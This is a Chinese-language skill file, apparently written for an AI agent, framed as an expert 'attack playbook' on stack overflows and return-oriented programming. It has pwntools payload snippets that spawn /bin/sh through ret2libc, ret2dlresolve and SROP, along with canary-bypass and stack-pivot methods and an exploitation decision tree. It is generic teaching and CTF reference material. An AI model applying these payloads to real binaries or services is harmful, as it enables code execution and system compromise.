---
name: stack-overflow-and-rop
description: >-
  栈溢出与 ROP——利用缓冲区溢出覆盖返回地址劫持控制流时用。
category: pwn
layer: technique
tags: [technique, pwn, stack, overflow, rop]
---

# 技能：栈溢出与 ROP —— 专家攻击剧本

> **加载判据**：专家级基于栈的利用技术。

## 1. 栈布局基础

```
高地址
┌─────────────────────┐
│   ...  （调用方）     │
├─────────────────────┤
│   返回地址           │  ← 覆盖目标（控制 EIP/RIP）
├─────────────────────┤
│   保存的 EBP/RBP     │  ← 覆盖以进行栈迁移
├─────────────────────┤
│   Canary（若启用）   │
├─────────────────────┤
│   局部变量           │  ← 缓冲区从这里开始
├─────────────────────┤
│   ...               │
└─────────────────────┘
低地址
```

| 元素 | x86（32 位） | x86-64（64 位） |
|---|---|---|
| 返回地址大小 | 4 字节 | 8 字节 |
| 保存的栈帧指针 | 4 字节（EBP） | 8 字节（RBP） |
| Canary 大小 | 4 字节 | 8 字节 |
| 调用约定 | 参数在栈上 | 先 RDI、RSI、RDX、RCX、R8、R9，然后栈 |
| 系统调用指令 | `int 0x80` | `syscall` |
## 2. 返回 libc（Return-to-libc）
当启用 NX（栈不可执行）时，将执行流重定向到 libc 函数。

### 经典 ret2libc（32 位）

```python
payload = b"A" * offset
payload += p32(system_addr)
payload += p32(exit_addr)  # system() 的伪返回地址
payload += p32(binsh_addr)  # 参数 1："/bin/sh"
```

### ret2libc（64 位）—— 参数需要 gadget

```python
pop_rdi = elf_base + 0x401234  # pop rdi; ret
payload = b"A" * offset
payload += p64(pop_rdi)
payload += p64(binsh_addr)
payload += p64(system_addr)
```

### Libc 基址泄露方法

| 方法 | 技术 | 时机 |
|---|---|---|
| puts@plt(puts@GOT) | 泄露已解析的 libc 地址 | GOT 已解析，puts 在 PLT 中 |
| write@plt(1, read@GOT, 8) | 通过 write 系统调用泄露 | write 可用 |
| printf("%s", GOT_entry) | 通过格式化字符串泄露 | printf 可控 |
| 部分覆盖 | 覆盖返回地址低位以跳转到泄露 gadget | 启用 PIE，已知低 12 位 |

```python
# 典型的泄露模式
rop = b"A" * offset
rop += p64(pop_rdi) + p64(elf.got["puts"])
rop += p64(elf.plt["puts"])
rop += p64(main_addr)  # 返回 main 以发送第二段 payload

io.sendline(rop)
leak = u64(io.recvline().strip().ljust(8, b"\x00"))
libc_base = leak - libc.symbols["puts"]
```

### one_gadget —— 单个 gadget 实现 RCE

```bash
$ one_gadget /path/to/libc.so.6
0x4f3d5  execve("/bin/sh", rsp+0x40, environ)
  constraints: rsp & 0xf == 0, rcx == NULL
0x4f432  execve("/bin/sh", rsp+0x40, environ)
  constraints: [rsp+0x40] == NULL
```

必须满足约束条件 —— 使用前检查寄存器/栈状态。
## 3. ROP 链构造

### 工具对比

| 工具 | 优势 | 命令 |
|---|---|---|
| ROPgadget | 全面搜索、链生成 | `ROPgadget --binary elf --ropchain` |
| ropper | 语义搜索、支持 JOP/COP | `ropper -f elf --search "pop rdi"` |
| pwntools ROP | 自动化链构建 | `rop = ROP(elf); rop.call('system', ['/bin/sh'])` |
| xrop | 快速 gadget 搜索 | `xrop -r elf` |

### 必备 gadget 模式

| 用途 | gadget | 使用场景 |
|---|---|---|
| 设置 RDI（参数 1） | `pop rdi; ret` | 大多数函数调用 |
| 设置 RSI（参数 2） | `pop rsi; pop r15; ret` | 双参数函数 |
| 设置 RDX（参数 3） | `pop rdx; ret`（少见） | 三参数函数，使用 ret2csu |
| 系统调用 | `syscall; ret` | 直接调用系统调用 |
| 栈迁移 | `leave; ret` | 将 RSP 移到可控缓冲区 |
| 栈对齐 | `ret`（单个 ret gadget） | 修正 movaps 所需的 16 字节对齐 |

**x86-64 栈对齐**：`system()` 和其他 libc 函数使用 `movaps`，要求 RSP % 16 == 0。如果对齐不正确，在调用前插入一个额外的 `ret` gadget。
## 4. ret2csu —— 通用的三参数控制

`__libc_csu_init` 几乎存在于所有动态链接的 ELF 二进制中，可提供最多 3 个参数的可控调用。

```nasm
; Gadget 1（csu_init + 0x3a）：pop 寄存器
pop rbx     ; 0
pop rbp     ; 1
pop r12     ; 调用目标（函数指针地址）
pop r13     ; 参数 3（rdx）
pop r14     ; 参数 2（rsi）
pop r15     ; 参数 1（edi = r15d）
ret

; Gadget 2（csu_init + 0x20）：可控调用
mov rdx, r13
mov rsi, r14
mov edi, r15d    ; 注意：只设置 edi（32 位），而非完整的 rdi
call [r12 + rbx*8]
add rbx, 1
cmp rbp, rbx
jne <loop>
; 继续执行，再次落入 gadget 1
```

**关键约束**：r12 必须指向目标函数的**指针**（例如 GOT 表项），而不是函数地址本身。设置 `rbx=0`、`rbp=1` 以跳过循环。
## 5. ret2dlresolve

伪造 ELF 动态链接结构，在不泄露 libc 的情况下解析任意函数（例如 `system`）。

### 攻击流程

1. 控制执行流以调用 `_dl_runtime_resolve(link_map, reloc_offset)`
2. 在已知可写地址伪造 `Elf_Rel`，指向伪造的 `Elf_Sym`
3. 伪造 `Elf_Sym`，其 `st_name` 指向伪造字符串 `"system\x00"`
4. 设置 `reloc_offset`，使解析器使用伪造结构
5. 将参数（`/bin/sh`）放在栈上或已知缓冲区中

```python
# pwntools 自动化（推荐）
from pwntools import *

rop = ROP(elf)
dlresolve = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
rop.read(0, dlresolve.data_addr)
rop.ret2dlresolve(dlresolve)
io.sendline(rop.chain())
io.sendline(dlresolve.payload)
```

### 32 位与 64 位的差异

| 方面 | 32 位 | 64 位 |
|---|---|---|
| 重定位类型 | `Elf32_Rel`（8 字节） | `Elf64_Rela`（24 字节） |
| 符号表条目 | `Elf32_Sym`（16 字节） | `Elf64_Sym`（24 字节） |
| 对齐 | 宽松 | 严格（必须满足 `ndx = (reloc_offset) / sizeof(Elf64_Rela)`，然后 `sym = symtab[ndx]`） |
| 版本检查 | 通常可跳过 | `VERSYM[sym_index]` 必须有效或为 0 |
## 6. SROP —— Sigreturn 导向编程

滥用 `sigreturn` 系统调用，从栈上的伪造 Signal Frame 一次性设置**所有寄存器**。

```python
from pwn import *

frame = SigreturnFrame()
frame.rax = constants.SYS_execve  # 59
frame.rdi = binsh_addr
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall_ret_addr
frame.rsp = new_stack_addr  # 可选的栈迁移

payload = b"A" * offset
payload += p64(pop_rax_ret) + p64(15)  # SYS_rt_sigreturn = 15
payload += p64(syscall_ret)
payload += bytes(frame)
```

**适用时机**：gadget 有限、没有 `pop rdx`、静态二进制，或需要将栈迁移到任意地址。
## 7. 栈迁移

当溢出长度受限时，将栈指针移到攻击者可控的缓冲区。

| 技术 | gadget | 前置条件 |
|---|---|---|
| `leave; ret` | `mov rsp, rbp; pop rbp; ret` | 控制保存的 RBP 指向伪造栈 |
| `xchg rsp, rax; ret` | 将 RSP 与 RAX 交换 | 控制 RAX（通过 gadget 链） |
| `pop rsp; ret` | 直接控制 RSP | 少见但强大 |
| SROP 栈迁移 | 在 SigreturnFrame 中设置 RSP | 只需 sigreturn gadget |

### leave;ret 栈迁移模式

```
溢出：[AAAA...][fake_rbp → buf][leave_ret_addr]
  第 1 次 leave：rsp = rbp → fake_rbp；pop rbp → *fake_rbp
  第 1 次 ret：  rip = leave_ret_addr
  第 2 次 leave：rsp = new_rbp → buf+8；pop rbp → *(buf)
  第 2 次 ret：  rip = *(buf+8) → buf 中 ROP 链的起点
```## 8. Canary 绕过

| 技术 | 条件 | 方法 |
|---|---|---|
| 暴力破解 | `fork()` 服务器（子进程中 canary 相同） | 逐字节（64 位需 256 × 7 = 1792 次尝试） |
| 格式化字符串泄露 | 存在 printf(user_input) | 用 `%N$p` 从栈上读取 canary |
| 栈读取 | 单字节溢出或部分读取 | 覆盖 canary 的空字节，通过错误/输出读取 |
| 线程 canary | 溢出可达 TLS | 同时覆盖 TLS 中的 `stack_guard`（位于 `fs:[0x28]`） |
| 信息泄露 | 未初始化的栈变量泄露 | canary 包含在泄露数据中 |
## 9. 工具快速参考

```bash
checksec ./binary                          # 查看保护机制（NX、canary、PIE、RELRO）
ROPgadget --binary ./binary --ropchain     # 自动生成 ROP 链
ropper -f ./binary --search "pop rdi"      # 语义化 gadget 搜索
one_gadget ./libc.so.6                     # 查找一次性 RCE gadget
pwn template ./binary --host x --port y    # 生成 pwntools 利用代码骨架
```## 10. 决策树

```
二进制存在栈溢出？
├── checksec：NX 已禁用？
│   └── 是 → 在栈上放 shellcode，返回到缓冲区（ret2shellcode）
│   └── 否（启用 NX）→
│       ├── 是否启用 Canary？
│       │   ├── 是 → fork() 服务器？→ 爆破 canary
│       │   │         格式化字符串？→ 泄露 canary
│       │   │         信息泄露？→ 读取 canary
│       │   └── 否 → 进入 ROP
│       ├── 是否启用 ASLR/PIE？
│       │   ├── PIE → 泄露代码基址（部分覆盖低 12 位，或信息泄露）
│       │   ├── 仅 ASLR → 泄露 libc 基址（puts@GOT、write@GOT）
│       │   └── 都没有 → 地址已知，直接 ROP
│       ├── 能泄露 libc 吗？
│       │   ├── 能 → ret2libc（system/execve）或 one_gadget
│       │   └── 不能 → ret2dlresolve（伪造解析）或 SROP
│       ├── 需要 3 个以上参数但没有 pop rdx？
│       │   └── ret2csu 或 SROP
│       ├── 溢出长度不足以容纳完整链？
│       │   └── 栈迁移（leave;ret、xchg rsp）
│       ├── 静态二进制（无 libc）？
│       │   └── SROP + 系统调用链（通过 sigreturn 执行 execve）
│       └── Full RELRO？
│           └── 无法覆盖 GOT → 瞄准 __free_hook、__malloc_hook、
│              或 _IO_FILE vtable（参见 ../arbitrary-write-to-rce/）
```
